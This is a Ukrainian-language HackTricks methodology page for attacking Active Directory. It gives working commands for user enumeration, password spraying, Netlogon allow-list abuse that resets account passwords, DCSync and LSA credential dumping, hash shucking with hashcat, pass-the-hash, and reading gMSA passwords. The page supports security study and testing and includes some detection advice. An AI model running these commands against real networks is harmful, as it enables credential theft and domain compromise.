# <span class="translation-source-anchor" id="active-directory-methodology"></span>Методологія Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Основний огляд

**Active Directory** — це фундаментальна технологія, що дає змогу **мережевим адміністраторам** ефективно створювати й керувати **доменами**, **користувачами** та **об’єктами** у мережі. Система розроблена з урахуванням масштабування: вона дає змогу впорядковувати велику кількість користувачів у зручні для керування **групи** та **підгрупи**, регулюючи при цьому **права доступу** на різних рівнях.

Структура **Active Directory** складається з трьох основних рівнів: **доменів**, **дерев** і **лісів**. **Домен** охоплює сукупність об’єктів, як-от **користувачі** або **пристрої**, які використовують спільну базу даних. **Дерева** — це групи таких доменів, об’єднаних спільною структурою, а **ліс** — це сукупність кількох дерев, з’єднаних **довірчими відносинами**, що утворюють найвищий рівень організаційної структури. На кожному з цих рівнів можна призначати окремі **права доступу** та **комунікації** .

Основні поняття **Active Directory** :

1. **Каталог** — містить усю інформацію про об’єкти Active Directory.
2. **Об’єкт** — позначає сутності в каталозі, зокрема **користувачів**, **групи** або **спільні папки**.
3. **Домен** — контейнер для об’єктів каталогу. У межах одного **лісу** можуть існувати кілька доменів, кожен зі своєю колекцією об’єктів.
4. **Дерево** — група доменів зі спільним кореневим доменом.
5. **Ліс** — найвищий рівень організаційної структури Active Directory, що складається з кількох дерев, між якими встановлено **довірчі відносини** .

**Служби домену Active Directory (AD DS)** охоплюють низку служб, необхідних для централізованого керування та комунікації в мережі. До них належать:

1. **Служби домену** — централізують зберігання даних і керують взаємодією між **користувачами** та **доменами**, зокрема забезпечують **автентифікацію** та **пошук** .
2. **Служби сертифікації** — відповідають за створення, розповсюдження та керування захищеними **цифровими сертифікатами**.
3. **Служби полегшеного доступу до каталогів** — підтримують застосунки, що працюють із каталогами, за допомогою **протоколу LDAP**.
4. **Служби федерації каталогів** — забезпечують можливість **єдиного входу** для автентифікації користувачів у кількох вебзастосунках протягом одного сеансу.
5. **Керування правами** — допомагає захищати матеріали, захищені авторським правом, обмежуючи їх незаконне розповсюдження та використання.
6. **Служба DNS** — має вирішальне значення для розпізнавання **доменних імен**.

Докладніше дивіться: [**TechTerms — визначення Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Автентифікація Kerberos**

Щоб дізнатися, як **атакувати AD** , потрібно добре **розуміти** **процес автентифікації Kerberos**.\
[**Прочитайте цю сторінку, якщо ви досі не знаєте, як це працює.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Шпаргалка

Можна скористатися [https://wadcoms.github.io/](https://wadcoms.github.io), щоб швидко переглянути, які команди можна виконати для перелікування/експлуатації AD.

> [!WARNING]
> Для зв’язку через Kerberos зазвичай **потрібне повне доменне ім’я (FQDN)** , щоб клієнт міг отримати квиток для правильного SPN. Під час доступу до комп’ютера за IP-адресою зазвичай використовується NTLM замість Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Розвідка Active Directory (без облікових даних/сеансів)

Якщо ви маєте доступ до середовища AD, але не маєте облікових даних/сеансів, можна:

- **Перевірити мережу на проникнення:**
  - Проскануйте мережу, знайдіть комп’ютери й відкриті порти та спробуйте **використати вразливості** або **отримати облікові дані** з них (наприклад, [принтери можуть бути дуже цікавими цілями](ad-information-in-printers.md)).
  - Перелік записів DNS може надати інформацію про ключові сервери домену, як-от вебсервери, принтери, спільні ресурси, VPN, медіасервери тощо.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Перегляньте загальну [**методологію тестування на проникнення**](../../generic-methodologies-and-resources/pentesting-methodology.md), щоб дізнатися більше про те, як це робити.
- **Перевірте, чи доступні служби SMB без пароля та як гість** (у сучасних версіях Windows це не працюватиме):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Детальніший посібник із перелікування сервера SMB можна знайти тут:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Перелічіть дані LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Детальніший посібник із перелікування LDAP можна знайти тут (зверніть **особливу увагу на анонімний доступ**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Отруїть мережу**
  - Отримайте облікові дані, [**видаючи себе за служби за допомогою Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Отримайте доступ до хоста, [**зловживаючи атакою ретрансляції**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Отримайте облікові дані, **виставивши** [**підроблені служби UPnP за допомогою evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Отримуйте імена користувачів/повні імена з внутрішніх документів, соціальних мереж і служб (переважно вебсайтів) у доменному середовищі, а також із загальнодоступних джерел.
  - Якщо ви знайдете повні імена працівників компанії, можна спробувати різні **формати імен користувачів AD (**[**прочитайте це**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Найпоширеніші формати: _Ім’яПрізвище_, _Ім’я.Прізвище_, _Ім’яПр_ (по 3 літери від кожного), _Ім’я.Пр_, _ІПрізвище_, _І.Прізвище_, _ПрізвищеІм’я_, _Прізвище.Ім’я_, _ПрізвищеІ_, _Прізвище.І_, 3 _випадкові літери та 3 випадкові цифри_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Перелік користувачів

- **Анонімний перебір SMB/LDAP:** Перегляньте сторінки про [**тестування на проникнення SMB**](../../network-services-pentesting/pentesting-smb/index.html) та [**тестування на проникнення LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Перебір Kerbrute**: коли запитується **неправильне ім’я користувача** , сервер відповідає **кодом помилки Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, що дає змогу визначити, що ім’я користувача неправильне. **Правильні імена користувачів** спричиняють або відповідь **TGT у відповіді AS-REP** , або помилку _KRB5KDC_ERR_PREAUTH_REQUIRED_, яка вказує, що користувач має пройти попередню автентифікацію.
- **Автентифікація без облікових даних через MS-NRPC**: використання рівня автентифікації 1 (без автентифікації) для інтерфейсу MS-NRPC (Netlogon) на контролерах домену. Метод викликає функцію `DsrGetDcNameEx2` після прив’язування до інтерфейсу MS-NRPC, щоб перевірити, чи існує користувач або комп’ютер, не використовуючи облікових даних. Цей тип перебирання реалізовано в інструменті [NauthNRPC](https://github.com/sud0Ru/NauthNRPC). Дослідження можна знайти [тут](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Сервер OWA (Outlook Web Access)**

Якщо ви виявили в мережі один із таких серверів, можна також виконати **перебір користувачів на ньому**. Наприклад, можна скористатися інструментом [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Списки імен користувачів можна знайти в [**цьому репозиторії GitHub**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) та в цьому ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Однак ще на етапі розвідки вам слід було з’ясувати **імена людей, які працюють у компанії** . Знаючи ім’я та прізвище, можна скористатися скриптом [**namemash.py**](https://gist.github.com/superkojiman/11076951), щоб згенерувати потенційно правильні імена користувачів.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Зловживання списком дозволених облікових записів у вразливому каналі Netlogon (Onelogon)

Навіть після встановлення виправлення для **Zerologon** на контролері домену явно внесені до списку дозволених облікові записи все ще можуть бути вразливими до **застарілої/вразливої поведінки захищеного каналу Netlogon**. Небезпечна конфігурація задається через GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** або відповідне значення реєстру **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Це значення — **дескриптор безпеки SDDL** (див. [Дескриптори безпеки](security-descriptors.md)). Будь-який обліковий запис або група, яким призначено відповідний ACE у DACL, можуть стати ціллю. Наприклад, `O:BAG:BAD:(A;;RC;;;WD)` фактично додає **Everyone** до списку дозволених.

Практичний порядок дій оператора:

1. **Визначте principals у списку дозволених** , перевіривши і **SYSVOL/GPO** , і **реєстр активного контролера домену**.
2. **Визначте SID** із SDDL та зіставте їх із реальними користувачами/комп’ютерами AD; надайте пріоритет **обліковим записам комп’ютерів контролерів домену**, **обліковим записам довіри** та іншим привілейованим комп’ютерам.
3. Неодноразово намагайтеся пройти **автентифікацію MS-NRPC / Netlogon** від імені облікового запису зі списку дозволених.
4. Після успішного підбору скористайтеся **встановленням пароля Netlogon** , щоб скинути пароль цільового облікового запису (у загальнодоступному PoC він встановлюється як порожній рядок).<sup>[[9]](#references)[[10]](#references)</sup>

Приклади швидкого аналізу / лабораторного тестування з загальнодоступного артефакту:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **Сканер** корисний, оскільки ефективний список дозволених може зберігатися в **SYSVOL**, у **реєстрі** або в обох місцях.
- Сам шлях експлуатації важливий, оскільки він **не потребує привілеїв адміністратора домену** після виявлення вразливого облікового запису.
- Компрометація **облікового запису комп’ютера контролера домену** , наприклад `DC$`, особливо небезпечна, оскільки скидання пароля може безпосередньо відкрити ширші шляхи до **захоплення AD** .
- **Можливість перебору** залежить від режиму: у загальнодоступному артефакті описано підхід «зустріч посередині», **24-бітний** перебір за наявності іншого облікового запису комп’ютера та повільніші **32-бітні** варіанти.

Зауваження щодо виявлення та посилення захисту:

- Перевірте політику списку дозволених і вилучіть усе, крім тимчасових, явно необхідних винятків для сумісності.
- Відстежуйте події **System** на контролерах домену **5827/5828/5829/5830/5831** , щоб виявляти випадки, коли вразливі підключення Netlogon відхиляються, виявляються або явно дозволяються політикою.
- Вважайте облікові записи в `VulnerableChannelAllowList` **високоризиковими** , доки не буде усунуто залежність від застарілих систем.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Знання одного чи кількох імен користувачів

Гаразд, ви вже знаєте дійсне ім’я користувача, але не маєте паролів… Тоді спробуйте:

- [**ASREPRoast**](asreproast.md): Якщо користувач **не має** атрибута _DONT_REQ_PREAUTH_ , можна **запросити повідомлення AS_REP** для цього користувача; воно міститиме дані, зашифровані ключем, отриманим із пароля користувача.
- [**Розпилення паролів**](password-spraying.md): Спробуймо **найпоширеніші паролі** для кожного з виявлених користувачів — можливо, хтось використовує ненадійний пароль (пам’ятайте про політику паролів!).
  - Зауважте, що можна також **перевіряти сервери OWA розпиленням паролів** , щоб спробувати отримати доступ до поштових серверів користувачів.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Отруєння LLMNR/NBT-NS

Ви можете **отримати** певні **хеші** виклику для зламування, якщо **отруїти** деякі протоколи **мережі**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Ретрансляція NTLM

Перерахування Active Directory дає змогу отримати імена користувачів, адреси електронної пошти та шаблони іменування, потенційні вузли й служби, які можна примусити до автентифікації. Використовуйте цей контекст, щоб визначити можливі [**атаки ретрансляції**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM і потенційні шляхи проникнення в середовище AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Розвідка та перевірка стану ретрансляції в NetExec на основі робочих просторів

- Використовуйте робочі простори **`nxcdb`** , щоб зберігати стан розвідки AD окремо для кожного завдання: `workspace create <name>` створює бази даних SQLite для кожного протоколу в `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap тощо). Перемикайте подання командою `proto smb|mssql|winrm`, а зібрані секрети переглядайте командою `creds`. Після завершення вручну видаліть конфіденційні дані: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- Швидке виявлення підмереж за допомогою **`netexec smb <cidr>`** показує **домен**, **збірку ОС**, **вимоги до підписування SMB** та **Null Auth**. Вузли з позначкою `(signing:False)` **уразливі до ретрансляції**, тоді як контролери домену часто вимагають підписування.
- Створюйте **імена вузлів у /etc/hosts** безпосередньо з виводу NetExec, щоб спростити вибір цілей:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Якщо через підписування **ретрансляцію SMB на контролер домену заблоковано** , усе одно перевірте стан **LDAP** : `netexec ldap <dc>` вказує на `(signing:None)` / слабке прив’язування каналу. Контролер домену, на якому потрібне підписування SMB, але вимкнено підписування LDAP, усе ще є придатною ціллю для **ретрансляції до LDAP** з метою зловживань, як-от **RBCD без SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Витоки облікових даних клієнтів через принтери → масова перевірка облікових даних домену

- Вебінтерфейси принтерів іноді **містять замасковані паролі адміністратора в HTML**. Перегляд вихідного коду/інструментів розробника може виявити пароль у відкритому вигляді (наприклад, `<input value="<password>">`), що дає змогу автентифікуватися через Basic і отримати доступ до сховищ сканувань/друку.
- Отримані завдання друку можуть містити **документи для адаптації нових працівників у відкритому вигляді** з паролями окремих користувачів. Під час перевірки зберігайте відповідність паролів користувачам:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Викрадення облікових даних NTLM

Якщо ви можете **отримати доступ до інших ПК або спільних ресурсів** за допомогою **порожнього облікового запису або гостьового користувача** , ви можете **розмістити файли** (наприклад, файл SCF), які, якщо до них якимось чином звернуться, с**провокують NTLM-автентифікацію на вашу адресу** , щоб ви могли **викрасти** **виклик NTLM** і зламати його:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Атаки Hash Shucking і NT-Candidate

**Hash shucking** використовує кожен наявний у вас NT-хеш як кандидат пароля для інших, повільніших форматів, ключовий матеріал яких безпосередньо походить від NT-хешу. Замість перебору довгих парольних фраз у квитках Kerberos RC4, викликах NetNTLM або кешованих облікових даних, передайте NT-хеші в режими Hashcat для NT-кандидатів і дозвольте їм перевірити повторне використання паролів, не розкриваючи їх відкритого тексту. Цей метод особливо ефективний після компрометації домену, коли можна зібрати тисячі поточних і попередніх NT-хешів.<sup>[[5]](#references)</sup>

Застосовуйте shucking, коли:

- У вас є набір NT-хешів із DCSync, дампів SAM/SECURITY або сховищ облікових даних, і потрібно перевірити повторне використання в інших доменах/лісах.
- Ви перехопили матеріал Kerberos на основі RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), відповіді NetNTLM або дані DCC/DCC2.
- Ви хочете швидко підтвердити повторне використання довгих парольних фраз, які неможливо зламати, і відразу перейти до Pass-the-Hash.

Цей метод **не працює** з типами шифрування, ключі яких не є NT-хешем (наприклад, Kerberos etype 17/18 AES). Якщо в домені примусово дозволено лише AES, потрібно повернутися до звичайних режимів підбору паролів.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Створення набору NT-хешів

- **DCSync/NTDS** — скористайтеся `secretsdump.py` з параметром history, щоб отримати якомога більше NT-хешів (і їхніх попередніх значень):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Записи історії значно збільшують набір кандидатів, адже Microsoft може зберігати до 24 попередніх хешів для кожного облікового запису. Щоб дізнатися більше про способи отримання секретів NTDS, дивіться:

{{#ref}}
dcsync.md
{{#endref}}

- **Дампи кешу кінцевих пристроїв** — `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (або Mimikatz `lsadump::sam /patch`) витягує локальні дані SAM/SECURITY і кешовані входи в домен (DCC/DCC2). Видаліть дублікати й додайте ці хеші до того самого списку `nt_candidates.txt`.
- **Зберігайте метадані** — фіксуйте ім’я користувача/домен, з якого отримано кожен хеш (навіть якщо список слів містить лише шістнадцяткові значення). Збіг хешів одразу покаже, який обліковий запис повторно використовує пароль, щойно Hashcat виведе відповідний кандидат.
- Надавайте перевагу кандидатам із того самого лісу або довіреного лісу: це максимізує ймовірність збігів під час shucking.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Режими NT-кандидатів Hashcat

| Тип хешу                                | Режим пароля | Режим NT-кандидатів |
| ---------------------------------------- | ------------- | ----------------- |
| Кешовані облікові дані домену (DCC)          | 1100          | 31500             |
| Кешовані облікові дані домену 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Попередня автентифікація AS-REQ Kerberos 5 etype 23      | 7500          | _N/A_             |
| TGS-REP Kerberos 5 etype 23 (Kerberoast) | 13100         | 35300             |
| AS-REP Kerberos 5 etype 23               | 18200         | 35400             |

Notes:

- Вхідні дані NT-кандидатів **мають залишатися необробленими NT-хешами у форматі 32 шістнадцяткових символів**. Вимкніть рушії правил (без `-r`, без гібридних режимів), оскільки модифікація спотворює матеріал ключа кандидата.
- Ці режими не є швидшими самі по собі, але простір ключів NTLM (~30 000 MH/s на M3 Max) приблизно у 100 разів швидший за Kerberos RC4 (~300 MH/s). Перевірка ретельно підібраного списку NT значно дешевша, ніж перебір усього простору паролів у повільному форматі.
- Завжди використовуйте **найновішу збірку Hashcat** (`git clone https://github.com/hashcat/hashcat && make install`), оскільки режими 31500/31600/35300/35400 з’явилися нещодавно.<sup>[[7]](#references)</sup>
- Наразі режиму NT для попередньої автентифікації AS-REQ немає, а для AES etype (19600/19700) потрібен відкритий пароль, оскільки ключі виводяться за допомогою PBKDF2 з паролів UTF-16LE, а не з необроблених NT-хешів.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Приклад — Kerberoast RC4 (режим 35300)

1. Перехопіть квиток RC4 TGS для цільового SPN за допомогою користувача з низькими привілеями (деталі див. на сторінці Kerberoast):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Перевірте квиток за допомогою свого списку NT:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat виводить ключ RC4 для кожного кандидата NT і перевіряє блок `$krb5tgs$23$...`. Збіг підтверджує, що обліковий запис служби використовує один із наявних NT-хешів.

3. Негайно перейдіть до PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   За потреби пізніше можна відновити відкритий пароль за допомогою `hashcat -m 1000 <matched_hash> wordlists/`.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Приклад — кешовані облікові дані (режим 31600)

1. Вивантажте кешовані облікові дані входу зі скомпрометованої робочої станції:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Скопіюйте рядок DCC2 для потрібного доменного користувача у файл `dcc2_highpriv.txt` і перевірте його:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Успішний збіг дає відомий вам NT-хеш, що підтверджує повторне використання пароля кешованим користувачем. Використайте його безпосередньо для PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) або підберіть його перебором у швидкому режимі NTLM, щоб відновити вихідний рядок.

Той самий алгоритм дій застосовується до challenge-response NetNTLM (`-m 27000/27100`) і DCC (`-m 31500`). Щойно знайдете збіг, можна запустити ретрансляцію, PtH через SMB/WMI/WinRM або повторно зламати NT-хеш за допомогою масок/правил офлайн.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Перерахування Active Directory З обліковими даними/сеансом

На цьому етапі потрібно **скомпрометувати облікові дані або сеанс дійсного облікового запису домену.** Якщо у вас є дійсні облікові дані або оболонка від імені користувача домену, **пам’ятайте, що наведені вище варіанти все ще можна використати для компрометації інших користувачів**.

Перш ніж починати автентифіковане перерахування, розберіться з **проблемою подвійного переходу Kerberos**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Розвідка

Компрометація облікового запису — це **важливий крок до оцінювання домену**, адже вона дає змогу виконувати автентифіковане **перерахування Active Directory**:

Щодо [**ASREPRoast**](asreproast.md), тепер можна знайти всіх потенційно вразливих користувачів, а щодо [**розпилення паролів**](password-spraying.md) — отримати **список усіх імен користувачів** і спробувати пароль скомпрометованого облікового запису, порожні паролі та нові перспективні паролі.

- Можна скористатися [**CMD для базової розвідки**](../basic-cmd-for-pentesters.md#domain-info)
- Також можна використати [**PowerShell для розвідки**](../basic-powershell-for-pentesters/index.html) — це буде менш помітно
- Також можна [**скористатися PowerView**](../basic-powershell-for-pentesters/powerview.md), щоб отримати докладнішу інформацію
- Ще один чудовий інструмент для розвідки в Active Directory — [**BloodHound**](bloodhound.md). Він **не надто непомітний** (залежно від вибраних методів збору даних), але **якщо вас це не турбує** , неодмінно спробуйте його. Дізнайтеся, де користувачі можуть підключатися через RDP, знайдіть шляхи до інших груп тощо.
  - **Інші інструменти для автоматизованого переліку об’єктів AD:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**Записи DNS домену AD**](ad-dns-records.md), оскільки вони можуть містити цікаву інформацію.
- **Інструмент із графічним інтерфейсом** , яким можна скористатися для перерахування каталогу, — **AdExplorer.exe** з пакета **SysInternal** Suite.
- Також можна шукати в базі даних LDAP за допомогою **ldapsearch** , щоб знайти облікові дані в полях _userPassword_ і _unixUserPassword_, а також у нотатках користувача _description_ та _info_ . Токен у формі пароля без позначки в полі _info_ — лише потенційний пароль: окремо перевірте його призначення та дійсність і не включайте вміст нотаток до звичайного виводу перерахування. Інші методи див. у матеріалі [Пароль у коментарі користувача AD на PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment).
- Перевірте **доступні** сценарії входу в домен і зіставлення дисків у `\\<dc>\NETLOGON` або `\\<dc>\SYSVOL\<domain>\scripts`, якщо це дозволено. У [документації Microsoft](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) описано роль спільного ресурсу NETLOGON як каталогу для сценаріїв. Спочатку отримайте список імен, а потім перевіряйте лише релевантні сценарії, доступні для читання, у межах обмеження розміру; не вивантажуйте весь спільний ресурс і не виводьте значення облікових даних під час звичайного перерахування. Виклик PowerShell [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **не** захищає пароль у відкритому вигляді, записаний у сценарії. Сам по собі виклик не доводить, що секрет жорстко задано в коді: простежте, звідки фактично надходить його значення, а потім окремо перевірте обліковий запис, дійсність облікових даних і привілеї. Скрипт для домену призначений для віддаленого перегляду спільних ресурсів і не є переліченням локального вузла.
- Якщо ви використовуєте **Linux**, можна також перелічити домен за допомогою [**pywerview**](https://github.com/the-useless-one/pywerview).
- Також можна спробувати такі автоматизовані інструменти:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Отримання всіх користувачів домену**

  У Windows дуже легко отримати всі імена користувачів домену (`net user /domain` ,`Get-DomainUser` або `wmic useraccount get name,sid`). У Linux можна скористатися: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` або `enum4linux -a -u "user" -p "password" <DC IP>`

> Хоча цей розділ про перерахування може здаватися невеликим, це найважливіша частина з усіх. Перейдіть за посиланнями (передусім на cmd, PowerShell, PowerView і BloodHound), навчіться перераховувати домен і практикуйтеся, доки не почуватиметеся впевнено. Під час оцінювання саме цей етап буде ключовим для пошуку шляху до DA або визначення, що нічого не можна вдіяти.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Передбачувані попередньо створені облікові записи комп’ютерів → доступ до пароля gMSA

Облікові записи комп’ютерів, створені для приєднання до домену за старим сценарієм, можуть зберігати передбачуваний початковий пароль. Модуль NetExec `pre2k` знаходить характерне значення `userAccountControl` `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) і намагається отримати квиток Kerberos TGT, використовуючи перші 14 символів імені комп’ютера в нижньому регістрі без кінцевого символу `$`. Розглядайте це значення UAC як критерій відбору кандидатів, а не як доказ слабкого пароля лише на підставі членства в групі **Pre-Windows 2000 Compatible Access** .<sup>[[18]](#references)[[20]](#references)</sup>

Використовуйте автентифіковане перерахування LDAP, щоб перевірити кандидатів і зберегти успішно отримані TGT. `ALL=True` розширює перевірку на об’єкти, що не відповідають стандартному фільтру `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Помилка стандартного прив’язування/прив’язування NTLM **не** спростовує цю знахідку: виконайте перевірку з параметром `-k`, FQDN, що вказує на DC, і годинником, синхронізованим із KDC. Після успішного запуску модуль записує списки кандидатів і отримані ccache у `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Після компрометації принципала комп’ютера проаналізуйте його вкладене членство в групах і вихідні права. Зокрема, принципали, зазначені в дескрипторі безпеки `msDS-GroupMSAMembership` gMSA, можуть читати `msDS-ManagedPassword`; у виводі NetExec з параметром `--gmsa` показано дозволені принципали та повертається поточний NT-хеш, якщо комп’ютер, що проходить автентифікацію, має відповідні права.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Потім оцініть отриманий gMSA так само, як будь-які інші облікові дані: перевірте членство в локальних групах і групах домену, права входу, SPN, делегування та доступні служби, перш ніж використовувати pass-the-hash. Цей спосіб отримання на основі ACL відрізняється від [Golden gMSA/dMSA](golden-dmsa-gmsa.md), за якого керовані паролі виводяться після компрометації кореневого ключа KDS.<sup>[[20]](#references)</sup>

Принципал комп’ютера також може мати вихідні права керування іншими об’єктами комп’ютерів або групами. Після отримання такого принципала окремо перевірте його вкладене членство та ефективні ACL: право запису в інший об’єкт комп’ютера може дозволити змінити обліковий запис, а права членства в групі — надати роль для входу. Самого лише прапорця staged-account, передбачуваної схеми іменування або зв’язку `GenericWrite` недостатньо, щоб довести наявність повного шляху.

